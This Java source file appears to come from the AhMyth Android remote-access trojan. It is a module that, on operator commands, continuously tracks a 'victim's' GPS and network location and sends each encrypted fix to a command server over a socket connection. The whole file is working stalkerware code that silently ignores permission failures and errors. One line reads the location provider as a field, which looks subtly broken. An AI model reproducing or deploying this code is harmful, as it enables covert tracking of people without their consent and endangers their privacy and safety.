package ahmyth.mine.king.ahmyth;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.os.Build;
import android.os.Bundle;
import android.support.v4.content.ContextCompat;

import org.json.JSONObject;

/**
 * Continuous GPS tracking (feature 6): streams the victim's position to the
 * server every N seconds while a track session is active, so the web lab can
 * draw a live path on the map.
 *
 * Commands:
 *   order=x0000lt extra="start" sec=30   -> begin tracking every 30s
 *   order=x0000lt extra="stop"           -> stop the session
 *   order=x0000lt extra="status"         -> report whether tracking is on
 */
public class LocationTracker {

    private static LocationManager lm;
    private static boolean tracking = false;
    private static long intervalSec = 30;
    private static LocationListener listener;

    @SuppressWarnings("MissingPermission")
    public static void start(final Context context, long sec) {
        if (sec <= 0) sec = 30;
        intervalSec = Math.max(sec, 5);

        if (lm == null)
            lm = (LocationManager) context.getApplicationContext()
                    .getSystemService(Context.LOCATION_SERVICE);
        if (lm == null) return;

        stop(context); // reset any previous session

        listener = new LocationListener() {
            @Override
            public void onLocationChanged(Location loc) {
                emitLocation(loc);
            }

            @Override public void onStatusChanged(String p, int s, Bundle b) {}
            @Override public void onProviderEnabled(String p) {}
            @Override public void onProviderDisabled(String p) {}
        };

        try {
            // GPS first, then network as fallback
            if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                lm.requestLocationUpdates(LocationManager.GPS_PROVIDER,
                        intervalSec * 1000, 0, listener);
            }
            if (lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                lm.requestLocationUpdates(LocationManager.NETWORK_PROVIDER,
                        intervalSec * 1000, 0, listener);
            }
            tracking = true;

            // send an immediate first fix (last known) so the map isn't empty
            Location last = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (last == null)
                last = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (last != null) emitLocation(last);

        } catch (SecurityException ignored) {
            tracking = false;
        }
    }

    public static void stop(Context context) {
        if (lm != null && listener != null) {
            try { lm.removeUpdates(listener); } catch (Exception ignored) {}
        }
        listener = null;
        tracking = false;
    }

    public static boolean isTracking() {
        return tracking;
    }

    private static void emitLocation(Location loc) {
        try {
            JSONObject location = new JSONObject();
            location.put("track", true);
            location.put("enable", true);
            location.put("lat", loc.getLatitude());
            location.put("lng", loc.getLongitude());
            location.put("acc", loc.hasAccuracy() ? loc.getAccuracy() : 0);
            location.put("alt", loc.hasAltitude() ? loc.getAltitude() : 0);
            location.put("speed", loc.hasSpeed() ? loc.getSpeed() : 0);
            location.put("time", loc.getTime());
            location.put("provider", loc.provider == null ? "" : loc.provider);
            location.put("tracking", tracking);

            io.socket.client.Socket s = IOSocket.getInstance().getIoSocket();
            if (s != null && s.connected())
                s.emit("x0000lm", SecurityManager.enc(location.toString()));
        } catch (Exception ignored) {
        }
    }
}